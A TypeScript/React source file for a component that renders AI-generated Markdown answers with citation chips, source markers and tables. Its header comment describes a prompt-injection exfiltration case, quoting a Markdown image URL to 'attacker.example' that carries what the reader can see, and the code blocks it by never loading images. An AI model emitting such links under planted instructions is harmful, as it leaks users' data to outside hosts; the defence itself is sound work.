// Shared renderer for AI-generated answer text (Ask/RAG page, doc Q&A
// tab, chat panel). LLM answers arrive as GitHub-flavored Markdown;
// before this component the app interpolated them as plain strings, so
// users saw raw `**bold**` asterisks and `-` bullets.
//
// Inline citation tokens like `[<doc-uuid>:page_3]` survive as badge
// chips: the text is preprocessed so each known token becomes a
// `citation:` pseudo-link, which the `a` component override swaps for
// whatever `renderCitation` returns. The preprocessing keeps the
// behavior the old plain-text renderer had — adjacent duplicate chips
// collapse, whitespace before trailing punctuation after a chip is
// tightened, and tokens for documents missing from the citation list
// stay as raw text instead of becoming broken links.
//
// Images never load. The answer is model output, and a prompt (including
// one planted in a document the model reads) can make it emit
// `![](https://attacker.example/?d=<what the reader can see>)`; an <img>
// would send that request from the reader's browser as soon as the answer
// renders. An image is shown as its alt text plus a plain link to the URL,
// which only a deliberate click follows.
import { createContext, useContext, useMemo, type ReactNode } from 'react'
import ReactMarkdown, { defaultUrlTransform } from 'react-markdown'
import remarkGfm from 'remark-gfm'
import remarkBreaks from 'remark-breaks'

import { findMarkers } from '@/components/ask/citations'

const CITATION_RE = /\[([0-9a-f-]{8,}(?::page_\d+)?)\]/gi
const CITATION_PROTO = 'citation:'
// A numbered source marker ("[2]"), rewritten into a pseudo-link the same way.
const MARKER_PROTO = 'cite-n:'

// True inside a rendered link, where an image's own link would nest an <a>
// in an <a>; there the image is its alt text only.
const InsideLink = createContext(false)

// What a Markdown image renders as: never an <img>.
function AnswerImage({ src, alt }: { src?: string; alt?: string }) {
  const insideLink = useContext(InsideLink)
  const label = alt?.trim() ?? ''
  // `src` has already been through urlTransform: an unsafe protocol arrives
  // as ''. A citation pseudo-URL is not a place to go.
  const href = src && !src.startsWith(CITATION_PROTO) ? src : ''
  if (insideLink || !href) return <>{label || null}</>
  return (
    <>
      {label && <>{label} </>}
      <a href={href} target="_blank" rel="noopener noreferrer nofollow" className="break-all underline">
        {href}
      </a>
    </>
  )
}

// Tighten a space the model leaves before trailing punctuation after a
// citation ("[1·p1] ." → "[1·p1].").
const tightenAfterChip = (s: string) => s.replace(/^[ \t]+([.,;:!?)\]…])/, '$1')

export interface AnswerMarkdownProps {
  text: string
  className?: string
  // Returns the chip to render for a known inline citation token
  // (`<doc-uuid>` or `<doc-uuid>:page_N`). Return null/undefined to
  // fall back to the raw `[token]` text.
  renderCitation?: (token: string) => ReactNode
  // Whether a doc id has citation data. Tokens failing this stay raw
  // text and are excluded from adjacent-duplicate collapsing, matching
  // the pre-Markdown renderer. Defaults to "all tokens are known".
  isCitation?: (docId: string) => boolean
  // Returns the element for a numbered source marker ("[2]"; "[2, 3]" is
  // two markers). Return null/undefined to keep the raw "[n]" text. Without
  // it, markers stay plain text.
  renderMarker?: (n: number) => ReactNode
  // Wraps a rendered table, for a surface that gives it a scroll box of its
  // own. Without it, a table renders as it is. Pass a stable function (a
  // module constant): a new one remounts every table on the render.
  renderTable?: (table: ReactNode) => ReactNode
}

// The few mdast fields the marker plugin reads and writes.
interface MdNode {
  type: string
  value?: string
  url?: string
  children?: MdNode[]
}

// Nodes whose text is never searched for markers: a marker inside a link would be a control
// inside a link (code is its own node type, never `text`, so it is skipped by construction).
const NO_MARKERS = new Set(['link', 'linkReference'])

// A text node with its numbered markers turned into `cite-n:n` links, one per number, so a comma
// list ("[2, 3]") becomes two markers. Unchanged (the same node) when it has none.
function splitMarkers(node: MdNode): MdNode[] {
  const text = node.value ?? ''
  const found = findMarkers(text)
  if (found.length === 0) return [node]
  const out: MdNode[] = []
  let pos = 0
  for (const m of found) {
    if (m.start > pos) out.push({ type: 'text', value: text.slice(pos, m.start) })
    for (const n of m.numbers) {
      out.push({ type: 'link', url: `${MARKER_PROTO}${n}`, children: [{ type: 'text', value: String(n) }] })
    }
    pos = m.end
  }
  if (pos < text.length) out.push({ type: 'text', value: text.slice(pos) })
  return out
}

function linkMarkers(node: MdNode) {
  if (!node.children || NO_MARKERS.has(node.type)) return
  node.children = node.children.flatMap((child) => {
    if (child.type === 'text') return splitMarkers(child)
    linkMarkers(child)
    return [child]
  })
}

// Remark plugin: numbered source markers ("[2]") in the answer's text, after the Markdown parse
// (review M1). Rewriting the raw text instead turned code such as `arr[1]` into `arr[1](cite-n:1)`.
// Which brackets are markers is the service's rule (`findMarkers`), so the buttons are the markers
// the service renumbered.
const remarkCiteMarkers = () => (tree: MdNode) => linkMarkers(tree)

// Rewrites citation tokens into `[token](citation:token)` Markdown links
// so they survive the Markdown parse as elements we can intercept.
function linkifyCitations(text: string, isCitation: (docId: string) => boolean): string {
  const re = new RegExp(CITATION_RE.source, 'gi')
  let out = ''
  let lastIdx = 0
  let prevChipKey: string | null = null
  let prevWasChip = false
  let m: RegExpExecArray | null
  while ((m = re.exec(text)) !== null) {
    let gap = text.slice(lastIdx, m.index)
    const token = m[1]
    const [docId, pagePart] = token.split(':page_')
    const known = isCitation(docId)
    const chipKey = known ? `${docId}:${pagePart ?? ''}` : null

    // Merge adjacent duplicate chips: same doc+page with only
    // whitespace between them collapses to a single chip.
    if (known && chipKey === prevChipKey && /^\s*$/.test(gap)) {
      lastIdx = m.index + m[0].length
      continue
    }

    if (gap) {
      if (prevWasChip) gap = tightenAfterChip(gap)
      out += gap
    }

    if (known) {
      out += `[${token}](${CITATION_PROTO}${token})`
      prevChipKey = chipKey
      prevWasChip = true
    } else {
      out += m[0]
      prevChipKey = null
      prevWasChip = false
    }
    lastIdx = m.index + m[0].length
  }
  let tail = text.slice(lastIdx)
  if (tail && prevWasChip) tail = tightenAfterChip(tail)
  return out + tail
}

export function AnswerMarkdown({
  text, className, renderCitation, isCitation, renderMarker, renderTable,
}: AnswerMarkdownProps) {
  const source = renderCitation ? linkifyCitations(text, isCitation ?? (() => true)) : text
  // One component for as long as `renderTable` is the same: a new type on each
  // render would remount the table, and everything above this re-renders it
  // (a keystroke in a composer, a chunk of a stream). The reader's scroll
  // offset, focus and selection would go with it.
  const table = useMemo(
    () => (renderTable
      ? ({ children }: { children?: ReactNode }) => <>{renderTable(<table>{children}</table>)}</>
      : undefined),
    [renderTable],
  )
  return (
    <div className={className}>
      <ReactMarkdown
        remarkPlugins={renderMarker ? [remarkGfm, remarkBreaks, remarkCiteMarkers] : [remarkGfm, remarkBreaks]}
        // The default transform strips unknown protocols; let our
        // citation and marker pseudo-links through, sanitize everything else.
        urlTransform={(url) =>
          (url.startsWith(CITATION_PROTO) || url.startsWith(MARKER_PROTO) ? url : defaultUrlTransform(url))}
        components={{
          a: ({ href, children }) => {
            if (href?.startsWith(MARKER_PROTO) && renderMarker) {
              const el = renderMarker(Number(href.slice(MARKER_PROTO.length)))
              return el != null ? <>{el}</> : <>[{children}]</>
            }
            if (href?.startsWith(CITATION_PROTO) && renderCitation) {
              const chip = renderCitation(href.slice(CITATION_PROTO.length))
              if (chip != null) return <>{chip}</>
              return <>[{children}]</>
            }
            return (
              <a href={href} target="_blank" rel="noopener noreferrer" className="underline">
                <InsideLink.Provider value>{children}</InsideLink.Provider>
              </a>
            )
          },
          img: ({ src, alt }) => <AnswerImage src={typeof src === 'string' ? src : undefined} alt={alt} />,
          ...(table && { table }),
        }}
      >
        {source}
      </ReactMarkdown>
    </div>
  )
}
